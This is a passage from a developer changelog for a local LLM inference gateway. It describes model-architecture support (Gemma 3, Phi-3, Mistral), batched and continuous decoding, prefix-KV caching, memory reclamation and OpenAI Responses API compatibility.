Only the tiny text-only Gemma 3 1B (`model_type: "gemma3_text"`) loaded before; the genuinely useful
4B/12B/27B ship as the **multimodal wrapper** (`model_type: "gemma3"`) and failed at load. The 4B was
added to the catalog, validation caught the failure (exactly why each addition is run, not assumed),
and the loader was fixed — four general changes in `gemma3.rs`, all validated end-to-end on
gemma-3-4b-it-4bit (answers correctly, `mlx_gemma3_wrapper_chat`):
- **Config nesting:** the text model lives under `text_config` (with `quantization` at the top level,
  grafted on). The wrapper omits most head fields, so `ModelArgs` now carries serde defaults matching
  HF `Gemma3TextConfig` (heads 8, kv 4, head_dim 256, sliding_window_pattern 6, query_pre_attn_scalar
  256, rope_theta 1e6, rope_local 1e4, vocab 262208) — verified to reconstruct 4B (heads→8), 12B
  (head_dim→256) and 27B exactly. Model-free unit test `wrapper_text_config_fills_gemma3_defaults`.
- **Weight prefix:** strip `language_model.` and skip `vision_tower.*` / `multi_modal_projector.*` so
  the text params line up; no materialized lm_head → tied embeddings (already handled).
- **RoPE scaling:** the wrapper sets linear scaling `{factor 8}`, which Gemma 3 applies to the GLOBAL
  layers only (local sliding-window layers stay unscaled). Threaded through `Attention::new` /
  `DecoderLayer::new`.
- **Stale index (general robustness):** some mlx-community uploads ship a `model.safetensors.index.json`
  that names sharded files (`model-0000N-of-…`) after the weights were consolidated into a single
  `model.safetensors`. Trust the index only when every shard it names exists; otherwise load every
  `*.safetensors` actually present. Fixes the load for any repo with a stale index, not just Gemma.

Catalog (`mlx-native-recommend-catalog`): with all the architectures now landed, `models::RECOMMENDED`
gained mid-tier entries so the picker has coder/general at a fits-16GB size, not just tiny + heavy —
**Qwen2.5-Coder 7B** (mid coder, same family as the 32B) and **Gemma 3 4B** (mid general). Both
validated by actually loading + answering. Fork rev `8c18fd23`.

## mlx-native — Gemma 3 batches too → EVERY dense family now serves concurrently
Completed: 2026-06-15
The last serial dense arch joins the batched path: two concurrent Gemma 3 sessions now share one
forward instead of queueing. Gemma 3 was the hold-out because its LOCAL layers attend only to the
last `sliding_window` (512) keys, and that per-layer windowed mask had to be threaded through the
batched decode (the per-row RoPE port — `BATCH_PAD_OFFSETS` + `set_batch_pad_offsets` in `gemma3.rs`
— is the same mechanism as Llama/Qwen2). The window plumbing is cheap because of the cache geometry:
at decode every row is right-aligned in the left-padded KV cache, so "keep the last `window` keys"
is a single uniform key-axis mask (`build_window_keep`: `kpos ≥ total − window`) AND-ed with the
per-row pad mask — no per-row window math. `dense_forward` gained a `Gemma3` arm, `is_batchable_arch`
includes it, and `run_batch` sets `gemma3::set_batch_pad_offsets` alongside the others (each model
reads only its own thread-local — harmless no-ops). OFF by default → B=1 serial path byte-identical
(`mlx_gemma3_chat` unchanged; windowing math still covered by `sliding_window_mask_bands_local_attention`).
Validated end-to-end (`mlx_gemma3_batched_two_concurrent`, cached gemma-3-1b-it-4bit): two concurrent
requests land in ONE `run_batch` call with distinct correct answers (`Paris` / `Tokyo`). **So now
EVERY dense family batches** — Qwen3 / Qwen3-MoE, Qwen2/2.5, Llama / Mistral / Phi-3 / SmolLM, and
Gemma 3 — plus the Qwen3.6 hybrid via its own `run_batch_hybrid`. No dense arch is left serial.
131/0. Fork rev `06fd0421`.

## mlx-native — the Llama family batches too (Mistral / Phi-3 / SmolLM / Llama-3.x)
Completed: 2026-06-15
Batched decode used to be Qwen-only — every dense Llama-family model (Llama 3.x, Mistral, Phi-3,
SmolLM, all of which load into `LoadedModel::Llama`) ran strictly serially, so concurrent sessions on
them queued instead of sharing a forward. Now they batch: ported qwen3's per-row-RoPE mechanism into
`llama.rs` (a `BATCH_PAD_OFFSETS` thread-local + `set_batch_pad_offsets`; `Attention` ropes q/k at
`cache.offset() − pad_i` per row via `forward_dynamic` when set, else the normal scalar offset). The
key-pad mask was already threaded through `AttentionInput.mask`, so it needed no change. `dense_forward`
gained a `Llama` arm and `is_batchable_arch` includes it; `run_batch` sets both arches' thread-locals
(only the loaded model reads its own — the extra setter is a harmless no-op). OFF by default → the B=1
serial path is byte-identical (`mlx_llama_chat` unchanged). Validated end-to-end
(`mlx_llama_batched_two_concurrent`, Llama-3.2-1B): two concurrent requests land in ONE `run_batch`
call with distinct correct answers (`Paris` / `Tokyo`). **Qwen2 / Qwen2.5 / Qwen2.5-Coder got the same
treatment** (identical per-row-RoPE port in `qwen2.rs`; `mlx_qwen2_batched_two_concurrent` on a cached
Qwen2.5-0.5B). So EVERY dense family now serves concurrent sessions in parallel with continuous
batching + per-row sampling — Qwen3 / Qwen3-MoE, Qwen2/2.5, Llama, Mistral, Phi-3, SmolLM (plus the
Qwen3.6 hybrid via its own path). 131/0. Fork rev `341ebb2c`. (Only Gemma 3 — its per-layer
local/global windowed masks need threading into the batched path — remains serial; a follow-up.)

## mlx-native — Gemma 3 sliding-window attention (local layers window correctly at long context)
Completed: 2026-06-15
Finishes the one deferred Gemma 3 gap. Its LOCAL (non-global) layers are supposed to attend only to
the last `sliding_window` (512) keys, but the initial port approximated them with full attention —
exact for short prompts, but diverging on long contexts (which coding agents hit). Now each layer
gets the right additive mask: GLOBAL layers stay full causal, LOCAL layers additionally drop keys
older than the window. Both masks are built over ABSOLUTE positions (`build_gemma_masks`) so they're
correct at decode (`offset > 0`), and they coincide whenever the whole context fits the window — so
short prompts are byte-unchanged (`mlx_gemma3_chat` still clean). A deterministic unit test proves
the local mask bands the causal mask to the window (prefill) and windows correctly at decode (no
model needed). The mask keeps the full KV cache, so memory is still O(context) — a bounded windowed
KV cache is a later optimization, not a correctness gap. Fork rev `f3e66904`.

## mlx-native — Gemma 3 (text) support — own model file + three general template/EOS/lm_head fixes
Completed: 2026-06-14
Opens Google's Gemma 3 family (`model_type: "gemma3_text"` / multimodal-wrapper `gemma3`). Unlike
Mistral/Phi-3 this is a genuine port (`gemma3.rs`): the `(1 + weight)` RMSNorm convention (f32),
embedding `sqrt(hidden)` scaling, per-head q/k RMSNorm, GELU(tanh) MLP, four norms per layer,
alternating local/global attention (per-layer RoPE base `rope_local_base_freq` vs `rope_theta`,
every `sliding_window_pattern`-th layer global), and `query_pre_attn_scalar^-0.5` scale; own
`Generate`, `LoadedModel::Gemma3`. Validated end-to-end (`mlx_gemma3_chat`, gemma-3-1b-it-4bit):
*"Paris is the capital of France."* (clean). Getting there required three fixes that are GENERAL
improvements, not Gemma-specific: (1) mlx-community 4-bit conversions ship a SEPARATE quantized
`lm_head` even for tied models (its quant params differ from the embedding's) — detect an `lm_head.*`
key and use it; (2) chat templates that emit `{{ bos_token }}` themselves (Gemma) got an empty BOS
because the minijinja context lacked it — `bos_token`/`eos_token` are now threaded into the render
context (a BOS-sensitive model was pure garbage without the leading `<bos>`); (3) the assistant
turn-end token `<end_of_turn>` (106) wasn't in EOS (config eos is only `<eos>`=1), so the model
over-ran into garbage past its answer — the worker now adds the tokenizer's turn-end token to EOS.
Added to `models::RECOMMENDED`; 131/0. Deferred: the 512 sliding window is approximated by full
attention (exact within the window); Gemma 2's logit soft-cap and the vision tower are separate.
Fork rev `9b4c844f`.

## mlx-native — Phi-3 support (fused-projection split into the Llama path, no new model file)
Completed: 2026-06-14
Opens Microsoft's Phi-3 family (`model_type: "phi3"`). Phi-3 is the Llama architecture but ships
FUSED projections — one `qkv_proj` and one `gate_up_proj` per layer instead of separate
`q/k/v_proj` + `gate/up_proj`. Instead of a whole new model file, `llama::load_phi3_model` splits
each fused tensor along the OUTPUT axis into the separate weights the Llama structure expects, then
returns a `llama::Model`. The 4-bit AFQ packing is along the INPUT axis, so row-slicing the
weight/scales/biases is exact (no unpacking). Phi-3 then runs on the existing Llama path — Generate,
batched decode, sampling, everything — with no new runtime variant (`"phi3" => load_phi3_model →
LoadedModel::Llama`). Validated end-to-end first try (`mlx_phi3_chat`, Phi-3-mini-4k-instruct-4bit):
*"The capital of France is Paris."* Added to `models::RECOMMENDED`; `supported_model_type` + the
dense-classification guard updated; 131/0. (Phi-3-mini-4k uses full RoPE; the 128k su/longrope
variant would need `rope_scaling` threaded — a small follow-up. Phi-3.5-mini is the same arch.)
Fork rev `0bfa4bd6`.

## mlx-native — verified Llama-family aliases + non-quantized (bf16) load (SmolLM2)
Completed: 2026-06-14
Closes two "quick & cheap" catalog verifies with one model. `mlx-community/SmolLM2-1.7B-Instruct` is
a non-Llama-3 `model_type: "llama"` checkpoint AND a non-quantized bf16 model, so running it
(`mlx_smollm_chat` → *"The capital of France is Paris."*) confirms both `mlx-native-llama-aliases`
(the wider Llama family runs on the shared llama path) and `mlx-native-fp16-verify` (the AFQ loader's
`quantization = None` branch loads full-precision MLX checkpoints, just using more RAM). The recent
`head_dim` config-tolerance fix held for SmolLM2 too. Added to `models::RECOMMENDED` as a tiny,
light, non-Qwen option.

## gateway — admission counters in /stats (fast-lane hits, shed/429, queued, admitted)
Completed: 2026-06-14
Finishes `concurrency-observability`. The `/stats` `admission` block now carries, alongside the
instantaneous window (limit / in-use / waiting / free), four cumulative scheduler counters:
`admitted` (total requests that got a slot), `fast_lane` (the subset that took a reserved fast-lane
slot), `shed` (rejected with HTTP 429 because the queue was full), and `queued` (had to wait for a
slot). They live in the `AdmissionScheduler`'s `State` under its existing mutex (no new atomics):
`take()` bumps `admitted` (+`fast_lane`), the full-queue path bumps `shed` before returning
`Overloaded`, a queued arrival bumps `queued`, and a pumped-but-cancelled waiter decrements back so
the count stays exact. Exposed through `AdmissionSnapshot` + a new `AdmissionScheduler::counters()`.
Test `counters_track_admit_fastlane_queue_and_shed` walks the full flow. The admission policy
(limit, fast-lane reservation, queue depth) is now tunable from data.

## mlx-native — Mistral / Mistral-Nemo support (Llama-path alias) — VALIDATED + 2 config fixes
Completed: 2026-06-14
Opens the Mistral family (`model_type: "mistral"`) at near-zero cost and validated it end to end
(*"Paris is the capital of France."* on Mistral-7B-Instruct-v0.3-4bit). Mistral / Mistral-Nemo are
architecturally Llama and upstream `mlx_lm` serves them with the *llama* class, so `LoadedModel::load`
routes `"llama" | "mistral" => llama::load_llama_model` and `supported_model_type` admits `"mistral"`
— no new fork model file. (The one delta, Mistral's 4096 sliding-window attention, is approximated by
the llama path's full attention: identical except beyond the window — fine for agents, bounded by the
KV preflight.) Running it surfaced two GENERAL config quirks (not the alias itself), both fixed in the
fork so the whole Llama family is more config-tolerant: (1) Mistral's `config.json` omits `head_dim`
→ `llama::ModelArgs.head_dim` is now `Option`, default `hidden_size/num_attention_heads`; (2) Mistral
ships `chat_template` as the older list-of-`{name,template}` form → `load_model_chat_template_from_str`
parses both the string and list forms (picking the `"default"` entry), with a unit test (and the
pre-existing broken `mlx-lm-utils` tests fixed along the way). Added to `models::RECOMMENDED`; fast
guards + `mlx_mistral_chat` network test; 131/0. Fork rev `3f230b2a`.

## mlx-native — idle-unload proven to reclaim memory (100%) + non-blocking unload + memory in /stats
Completed: 2026-06-14
Follow-through on the worker-join `Drop`: proves it actually frees the model's RAM and stops it
blocking the runtime. (1) **Proof it reclaims memory.** MLX weights live in unified-memory Metal
buffers that process RSS does NOT capture (an `ps -o rss` probe saw the load add only ~600 MB and free
~0). Added a fork `mlx_rs::memory` module wrapping mlx-c's `mlx_get_active_memory` / peak / cache, and
a test (`mlx_drop_reclaims_memory`) using MLX's own counter: load a model, chat, drop the backend —
`active before=0MB → after_load=2197MB → after_drop=0MB`, i.e. **100% of the model's Metal memory is
reclaimed** on drop. So idle-unload genuinely returns the RAM. (2) **Non-blocking unload.** The
`Drop` now joins the worker (blocks until buffers free), so `unload()` doing `*backend = None` inline
under the `backend` RwLock would stall every concurrent `current()` reader and block a tokio thread.
Fixed: take the backend out of the lock first (so `current()` reports unloaded immediately), then free
it on `spawn_blocking`. (3) **Observability.** `/stats` now reports `mlx_memory_mb` (active / peak /
cache) — watch the model's footprint, and watch `active` drop to ~0 after an idle-unload.

## mlx-native — verified batching fires through the admission layer + batch observability
Completed: 2026-06-14
Closes the loop on the batched-decode work: confirmed that concurrent load actually batches through
the real production path, and exposed it operationally. The gateway serves every request via
`concurrency::admit_wrap(backend)` with `limit = concurrency_capacity() = batch_cap()`, so a new test
(`mlx_admit_wrap_batches_e2e`) wraps the REAL MLX backend the same way, asserts the admission limit is
2, and fires two concurrent requests — admission lets BOTH reach the worker and they land in ONE
`run_batch` (`Paris`/`Tokyo`, `run_batch calls=1`). So the batching isn't serialized by admission; it
fires end-to-end. Observability: promoted the batched-decode counters to real metrics
(`mlx_native_backend::batch_stats()` → runs / rows / mid-decode admits / peak batch size) updated in
`run_batch`/`run_batch_hybrid` + on each continuous admit, and surfaced them in the gateway `/stats`
JSON alongside a new `admission` block (limit / in-use / waiting / free). `/stats` now answers "how
many concurrent requests actually share a forward" — `batch.avg_occupancy = rows/runs`, `batch.max`
the high-water size, `batch.admits` the continuous admissions. Verified live: after a 2-row batch,
`batch_stats()` reports `runs=1 rows=2 admits=0 max=2`. Default (no-feature) build returns `None`.

## mlx-native — join the worker thread on drop (deterministic unload + model swap)
Completed: 2026-06-14
`MlxNativeBackend` spawned its `!Send` model-owning worker thread **detached** (the `JoinHandle`
was discarded) with no `Drop`, so dropping a backend only closed the job channel and let the worker
free its ~8–15 GB of MLX buffers **asynchronously**. A subsequent model load then raced that teardown
on the shared single-stream Metal context — so an unload didn't deterministically reclaim RAM, and a
load→unload→load swap could corrupt MLX state. Fix: keep the worker `JoinHandle` and add a `Drop` that
closes the channel (the sender is now an `Option`, taken first so `blocking_recv` returns and the
worker exits) then **joins** the thread — the model's buffers are fully freed before drop returns.
Validated by `mlx_sequential_backend_loads`: load a backend, run a **batched** decode, drop it
(join+free), then load a *second* backend in the same process and chat — both answer correctly
(previously the second load hit corrupt MLX state). This is the model-unload-on-idle / model-swap
path. (Note: running multiple model `#[tokio::test]`s in one `cargo test` process still crashes —
each test spins its own tokio runtime; that's a harness artifact, not the production path. Run model
e2e tests individually, as the `#[ignore]` markers already imply.)

## mlx-native — batched sampling (temperature/top-p/top-k requests batch too, not just greedy)
Completed: 2026-06-14
Batched decode is no longer greedy-only. The new fork sampler
`qwen3::sample_rows(logits[B,vocab], temp[B], top_k[B], top_p[B])` samples one token per row with
each row honoring its OWN temperature / top-k / top-p, via a single unified nucleus path: `top_k <= 0`
and `top_p >= 1` keep all tokens (plain temperature-categorical), and `temp == 0` is a per-row argmax
override — so a single batch can MIX greedy and sampling requests. The batching gate relaxed from
`is_greedy` to `is_batchable`: any request batches unless it needs a repetition penalty (per-row
history scattered into the logits) or a fixed seed (per-row RNG keys), which stay on the serial path.
`run_batch`/`run_batch_hybrid` build per-row `[B]` param arrays from each row's `SamplingParams` and
call `sample_rows` in place of argmax at every selection point (the decode step, mid-decode admission,
and the first token after prefill). Validated: the fork's `sample_rows_per_row_collapses_to_argmax`
proves a mixed per-row batch each collapses to its own argmax deterministically; the existing greedy
end-to-end tests now route through `sample_rows` at temp 0 and stay byte-exact (`Paris`/`Tokyo`/
`Berlin`); and `mlx_batched_sampling_two_concurrent` confirms two `temperature=0.7` requests batch
(`run_batch calls=1`, previously they fell back to serial) and stream coherent output. This widens how
many concurrent requests actually share a forward — real agents often run with temperature > 0.

## mlx-native — continuous batching (admit queued requests into a live batch mid-decode)
Completed: 2026-06-14
Batched decode no longer waits for the whole batch to drain before serving the next request. While
a batch decodes, `run_batch`/`run_batch_hybrid` now ADMIT queued greedy jobs from the worker channel
into freed or spare slots (up to `ROZUM_BATCH`): a short request that finishes frees its slot, and a
waiting request is prefilled and stacked into the batch on the next step instead of idling — better
GPU utilization under uneven response lengths and bursty arrivals. The decode loop tracks the KV
`width` and each row's pad explicitly (invariant `pad_i = width − len_i`); admitting a row grows the
shared width (left-padding existing rows) only if the new prompt is longer, then concatenates it on
the batch axis (dense KV or the heterogeneous hybrid `LayerCache`). It's byte-exact by the same
argument as the initial ragged assembly — the new row's left-pad is masked and its RoPE offset is
its true position — so an admitted row decodes identically to running alone. Non-greedy jobs pulled
from the queue are run serially afterward; a lone greedy request still goes serial (keeping the
prefix-KV LRU). Validated end-to-end (`mlx_continuous_admit_three`): three concurrent requests with
`ROZUM_BATCH=2` — the first two batch, the third is admitted into a freed slot mid-decode (ONE
`run_batch` call, `BATCH_ADMIT_COUNT` confirms the admission), and each returns its own correct,
uncontaminated answer (`Paris` / `Tokyo` / `Berlin`). All dense + hybrid byte-exact and scheduler
tests remain green.

## mlx-native — batched/parallel decode for hybrid Qwen3.6 (the primary coding model)
Completed: 2026-06-14
Extends batched decode to the hybrid Qwen3.6 arches (dense `Qwen35` + MoE `Qwen35Moe`) — the models
that actually run the coding agents — so two+ concurrent sessions share one forward. The feared
blocker ("the GatedDeltaNet recurrence can't be left-padded") was a non-issue: we prefill each
sequence separately, so no pad token ever advances the recurrence, and the GDN state is fixed-size
per row. The GatedDeltaNet turned out to be **already batch-generic and row-independent** (kernel
grid spans `b*hv`, conv+recurrent state is `[B,…]`) — proven byte-exact by a synthetic probe with no
model load (`gated_delta_batches_row_independent`). So hybrid batched decode is just: the dense
ragged path for the full-attention layers (left-pad+stack KV, per-row RoPE + key-pad mask, ported to
`qwen3_5::Attention` via two thread-locals — OFF by default, B=1 byte-identical) **plus stacking the
fixed-size conv + recurrent state on the batch axis for the GatedDeltaNet layers** (no padding, rope,
or mask). `run_batch_hybrid` assembles the heterogeneous `qwen3_5::LayerCache` and serves both hybrid
arches (shared Model API); the worker routes hybrid greedy batches to it via `is_hybrid_arch`.
Validated on the real Qwen3.6-27B: **byte-exact** per row vs serial decode incl. the padded row
(`mlx_hybrid_batched_ragged_byte_exact`); two concurrent sessions batch into ONE call with distinct,
uncontaminated answers — `"Paris"` / `"Red"` (`mlx_hybrid_batched_scheduler_two_concurrent`); and
**2.30× throughput** at B=2 (`mlx_hybrid_batched_decode_throughput`, test profile — even higher than
dense's 1.98× because hybrid decode launches more ops per token for batching to amortize). With
single-stream hybrid decode already maxed (~90% of Python), batching is now the only lever that
scales hybrid throughput, and it works. Fork rev `9a3b3949`.

## mlx-native — batched/parallel decode (dense Qwen3): 2 concurrent sessions in one forward
Completed: 2026-06-14
The native MLX backend was capacity-1: one worker thread ran jobs strictly serially, so two
sessions (Claude Code + Codex, or several meeting-room agents) serialized — the second queued
behind the first. It now **batches concurrent greedy requests through one `forward`**. With
`ROZUM_BATCH=N` (default 1 = the proven serial path), `worker_main` drains up to N already-admitted
jobs within a small `ROZUM_BATCH_WINDOW_MS` window (default 10ms), batches the greedy (argmax) ones
(≥2) via `run_batch`, and runs everything else — non-greedy requests, single jobs, non-batchable
arches (Llama/Qwen2/hybrid Qwen3.6) — on the existing serial prefix-KV path. `run_batch` prefills
each sequence separately (correct per-sequence KV, keeps prefix reuse), assembles one left-padded
batched cache (`ConcatKeyValueCache::{kv_used, from_kv}`), then decodes all rows together: per-row
RoPE via `qwen3::set_batch_pad_offsets` + a per-row left-pad mask, argmax per row, per-sequence
detok/stream (`BatchSeq`), and retires a row on EOS/max-tokens/runaway by slicing it out
(`take_axis`) and re-assembling the mask/offsets. `concurrency_capacity()=Some(ROZUM_BATCH)` so
admission admits B. **Why it's a real win:** decode is ~92% CPU graph-build, and batching does ONE
build for B sequences — it amortizes exactly the cost `mlx-native-perf-compile` couldn't reduce
(`mx.compile` was net-negative here), so the two perf threads converge. Validated: B=2 throughput
**126.3 vs 63.9 t/s = 1.98×** (`mlx_batched_decode_probe`); ragged forward byte-exact to 1 bf16 ulp
(`mlx_batched_ragged_byte_exact`); end-to-end `mlx_batched_scheduler_two_concurrent` — two
concurrent requests batch into ONE `run_batch` call and each row gets its own uncontaminated answer
(`France="Paris." Japan="Tokyo"`). B=1 path is byte-identical to before (per-row rope OFF by
default) — zero regression. Continuous batching (admit a queued job mid-decode) and hybrid Qwen3.6
batching are follow-ups.

## launch — `rozum launch codex` works out-of-box (+ quiet /v1/models)
Completed: 2026-06-14
Codex now launches against the local gateway like Claude already does. Codex **ignores
`OPENAI_BASE_URL`** and (≥ 0.137) needs the Responses API, so `rozum launch` detects a `codex`
program and injects the `-c` overrides on top of the user's `~/.codex` (left intact):
`model_provider=rozum`, `model_providers.rozum.base_url=…/v1`, `wire_api="responses"`,
`env_key="OPENAI_API_KEY"`, and `-m local` (only if the user didn't pass a model). Verified:
`rozum launch --model <spec> -- codex exec "…" --dangerously-bypass-approvals-and-sandbox` →
Codex connects (`provider: rozum`) and answers, `rc=0`. Also: `/v1/models` now returns an empty
`models: []` next to the OpenAI `data` so Codex's model-list refresh stops logging a non-fatal
"failed to refresh available models" warning (its `Model` entries have many required fields, but
the launch forces `-m local`, so the list is unused).

## mlx-native — prefix-KV cache: per-session LRU (interleaved sessions each reuse)
Completed: 2026-06-14
The prefix cache kept a single slot per worker, so *interleaved* conversations thrashed it:
session A's turn → session B's turn evicts A → A's next turn re-prefills from scratch (no
reuse for anyone). This matters whenever more than one conversation shares a gateway — several
meeting-room agents, or Claude Code + Codex at once. Replaced the single slot with a small
**LRU** (`PrefixStore`, default 4 slots, `ROZUM_PREFIX_CACHE_SLOTS`): each request reuses the
stored conversation it extends via a **longest-prefix match** (`best_match`), content-based so
no per-dialect session id is needed; the matched entry is replaced at MRU, an unmatched (new)
conversation inserts + evicts the LRU. A worker serves one model, so only the dense or the
hybrid LRU is populated. Verified live (small dense model, A1/B1/A2/B2 interleaved):
`SLOTS=4 → 2 reuse fires` (both A2 and B2 reuse their own prefix), `SLOTS=1 → 0` (thrash).
Each slot holds a conversation's KV, so it costs memory — lower the slot count for very long
contexts. Unit test `prefix_store_best_match`; byte-exact reuse tests still green.

## mlx-native — prefix-KV cache: key on the conversation boundary (make reuse fire)
Completed: 2026-06-14
The prefix-KV cache (dense + hybrid) was keyed on the **full prompt**, so reuse never
actually fired: the trailing generation prompt — especially the thinking-off
`<think></think>` prefill — does NOT recur next turn (the same turn is later re-rendered
as a *completed* message), so consecutive prompts share only the **conversation** prefix
(measured: LCP 3525/3529 — they diverge in the last 4 tokens). With `starts_with(full
prompt)` the match failed every time (`reuse_len=0`), and the byte-exact tests passed
*vacuously* (fresh == fresh). Fix: persist + key on the **conversation boundary** (the
prompt rendered without the generation prompt, `render_prompt_opt(add_gen=false)`); the
next turn `starts_with` that and reuses it. For hybrid, the Linear-state snapshot is now
taken at that boundary too — prefill the conversation part, snapshot, then forward the
tiny generation-prompt tail (`Generate::set_gen_prompt_len`, fork rev `c9ee1940`),
byte-exact (the split is position-local + causal). **Now reuse fires** (e.g.
`reuse=3522/3547, prefill 25 new tokens`) and a turn-2 prefill on a ~3.5k-token context
drops **2.62s → 0.13s (~20×)**. Byte-exact tests now genuinely exercise reuse.

## Gateway — `POST /v1/responses` (OpenAI Responses API): Codex now works
Completed: 2026-06-14
Codex CLI ≥ 0.137 dropped `wire_api="chat"` and **requires** the OpenAI Responses API; the
gateway only had `/v1/chat/completions` (+ Anthropic `/v1/messages`), so Codex got 404 and was
**fully blocked**. Added `responses_handler`: it translates the Responses request
(`instructions` → system; `input` items — messages / `function_call` / `function_call_output`;
flat `tools`; `max_output_tokens`) into the internal `ChatBackend` and streams the typed
Responses SSE protocol (`response.created` → `output_item.added`/`content_part.added` →
`output_text.delta` → `output_text.done`/`content_part.done`/`output_item.done` →
`function_call` items (`arguments.delta`/`.done`) → `response.completed`; non-stream returns the
final `response` object). One render fix was needed: Codex sends a top-level `instructions`
**and** a `developer` message — two system turns — which the Qwen3.6 template rejects
("System message must be at the beginning."); the conversion now folds all system/developer text
into one leading system message. **Codex e2e build task PASSES end-to-end** (`reverse-cli`,
`cargo run -- hello` → `olleh`, `rc=0`, ~71 s). Tests: input/tool conversion, multi-system fold,
response-object shape, SSE smoke.

## mlx-native — prefix-KV cache reuse for the hybrid Qwen3.6 arches
Completed: 2026-06-14
Extends prefix reuse to the hybrid Qwen3.6 models (Qwen35 + Qwen35Moe — the models the e2e
runs). Their `Full(KV)` layers truncate to the shared prefix like dense; their `Linear`
GatedDeltaNet layers carry a **recurrent** state that can't be truncated, so it is deep-copied
(`Array::deep_clone` → own buffer, survives decode buffer donation) at the **end of prefill**
(offset == prompt len) and restored on the next reuse. Fork (`fd284599`):
`LayerCache::{truncate, snapshot, restore}` + `LinearSnap`, `Generate::with_cache` (start from a
pre-populated cache, snapshot the Linear state right after the prefill step) +
`into_cache_and_snapshot`. rozum: `stream_generation` returns the iterator so the hybrid arms
reclaim the cache + snapshot; the worker persists `HybridPrefix{ids, cache, snap}`, and on reuse
truncates Full + restores Linear + prefills only the new suffix. **Byte-exact** vs a fresh
prefill (integration test `mlx_prefix_reuse_byte_exact_hybrid` on the deterministic Qwen3.6-27B).
Now every agentic turn — dense OR hybrid — skips re-prefilling the growing conversation.

## mlx-native — prefix-KV cache reuse across agentic turns (dense)
Completed: 2026-06-14
Every Claude Code / Codex turn used to re-prefill the **entire growing conversation** (a fresh
cache per request) — the dominant agentic latency, not decode. The cap-1 worker now persists the
previous request's prompt ids + KV; when the next prompt strictly extends it (the append-only
agentic-loop case) it truncates the cache to the shared prefix and prefills only the **new
suffix**. Byte-exact — the kept `[0,reuse)` KV is exactly what a fresh prefill computes, and
`create_attention_mask` builds the causal mask from the cache offset (integration test
`mlx_prefix_reuse_byte_exact`: reuse output == fresh prefill). Dense arches (Qwen3 / Qwen3-MoE /
Llama / Qwen2); needs the new fork method `ConcatKeyValueCache::truncate`. Hybrid (Qwen3.6) is a
scoped follow-up (its recurrent state needs snapshotting, not truncation). `ROZUM_PREFIX_CACHE=0`
disables.

## mlx-native — runaway-stop: bound a single runaway generation (reliability)
Completed: 2026-06-14
One greedy generation could loop (repeat a short block / never emit EOS) and generate to the
client's large `max_tokens`, pinning the cap-1 worker for minutes (the e2e `test` task hit a
600 s hang, `result=None`). Two guards in the backend: a hard `max_tokens` ceiling
(`DEFAULT_OUTPUT_CEILING=8192`, `ROZUM_MAX_OUTPUT_TOKENS` overrides) and `is_runaway_loop` in
`stream_generation` — stop when the last 64 generated tokens are exactly periodic with period
≤16 (a short block repeated ≥4×), which catches a greedy loop in ~64 tokens with no false
positives on real text (`ROZUM_REPEAT_GUARD=0` disables). `--max-turns` does NOT help (it bounds
the agentic loop, not one generation). Unit test `runaway_loop_detection`.

## Gateway — parse Qwen3.6's `<function=>` XML tool-call format (agentic coding fix)
Completed: 2026-06-13
Qwen3.6 emits tool calls in EITHER the JSON form
(`<tool_call>{"name":…,"arguments":…}</tool_call>`) OR the Hermes-style XML form
(`<tool_call><function=NAME><parameter=K>V</parameter>…</function></tool_call>`), chosen
nondeterministically. The backend only parsed the JSON form, so the XML calls were
silently dropped — the `<tool_call>` opener suppressed text streaming, the parse then
failed, and the client got an **empty response** with the tokens lost. For agentic
coding (Claude Code / Codex, which live in multi-step tool loops) this meant tool calls
randomly failing. Now `parse_tool_calls` accepts both forms, tolerates a missing
`</tool_call>` (model hit EOS after a complete body), and falls back to emitting the raw
run as text if a `<tool_call>` appeared but nothing parsed — so tokens are never silently
swallowed. Verified read→write_file end-to-end (5/5 OpenAI, 3/3 Anthropic).

## Gateway — CC/Codex compatibility fixes (audit)
Completed: 2026-06-13
A synthetic audit of the gateway against the OpenAI (Codex) and Anthropic (Claude Code)
dialects found the core protocol solid (streaming SSE, non-stream JSON, tool-use, stop
reasons, 422 validation). Two fixes:
- **stream default**: an absent `stream` field defaulted to SSE; the OpenAI/Anthropic
  specs default to non-streaming JSON. A client that omits `stream` now gets JSON, not an
  unparseable SSE stream. (Streaming clients — CC, Codex — always send `stream:true`.)
- **`--enable-thinking` flag (reasoning OFF by default)**: reasoning models (Qwen3) emit
  `<think>…</think>` — even an empty `<think></think>` — which leaked into CC/Codex content.
  The gateway now renders the chat template with `enable_thinking=false` by default (the
  prompt prefills a closed `<think></think>`, so the generated output is clean); pass
  `rozum gateway --enable-thinking` (or set `ROZUM_ENABLE_THINKING`) to turn reasoning back on.
- (`/v1/models` id `claude-rozum-<spec>` is intentional — `rozum launch` exports it as
  `ANTHROPIC_MODEL` so CC pre-selects the local model.)

## Gateway — hybrid decode now pipelines (prod path 62 → ~96 t/s)
Completed: 2026-06-13
The in-process gateway path (`MlxNativeBackend.chat`) decoded the Qwen3.6 hybrid models
~30% slower than the raw engine because `stream_generation` ran each token's GPU sync
(`eval` + `token.item()` host readback) serially, with `pipeline=false` left over from
when the GatedDeltaNet kernel blocking-eval'd its state per call. The retain fix
(`ROZUM_MLX_RETAIN`) removed that eval, so the hybrid models now pipeline like the dense
ones — the next token's forward `async_eval`s while the current token's id is read back.
Prod `backend.chat` decode 62 → ~96 t/s (the per-token sync 14ms → 0); byte-identical
output. (Profiling showed detokenization was never the cost — 0.03 ms/token.) Adds a
prod-path perf test (`mlx_moe_backend_chat_tps`) + a `hybrid_models_need_retain` guard.

## MLX native runtime — pre-allocated KV cache
Completed: 2026-06-13
`ConcatKeyValueCache` now pre-allocates its key/value buffers in 256-position blocks and
writes each decode step in place (`slice_update`), returning a `[:offset]` view — instead
of `concatenate`-ing (and reallocating) the entire history every step (mirrors Python
`mlx_lm`'s `KVCache`). The per-step O(context) copy becomes an amortised O(1) write (one
growth concat every 256 steps); decode t/s is flat across context. Decode output is
byte-identical (greedy IDs unchanged, all chat tests pass); chunked-vs-single prefill
stays argmax-exact (~1 bf16 ulp from the strided-slice SDPA on non-step-aligned single
passes). For long sessions this removes the realloc churn. Fork `d197d1da`.

## MLX native runtime — decode perf root-caused & fixed (+2.7× MoE)
Completed: 2026-06-13
Closed the native-MLX decode gap vs Python `mlx_lm` for the Qwen3.6 hybrid models.
- **Root cause:** `GatedDeltaNet` scaled q/k by `Array::from_f32(inv_scale)` — a *strong*
  f32 0-dim array — which promoted the whole hidden stream bf16→f32 at the first GDN
  layer (Python multiplies by a python float, staying bf16). The f32 stream then forced
  ~1000 bf16→f32 casts/token on the quantized scales/biases at every matmul and ran the
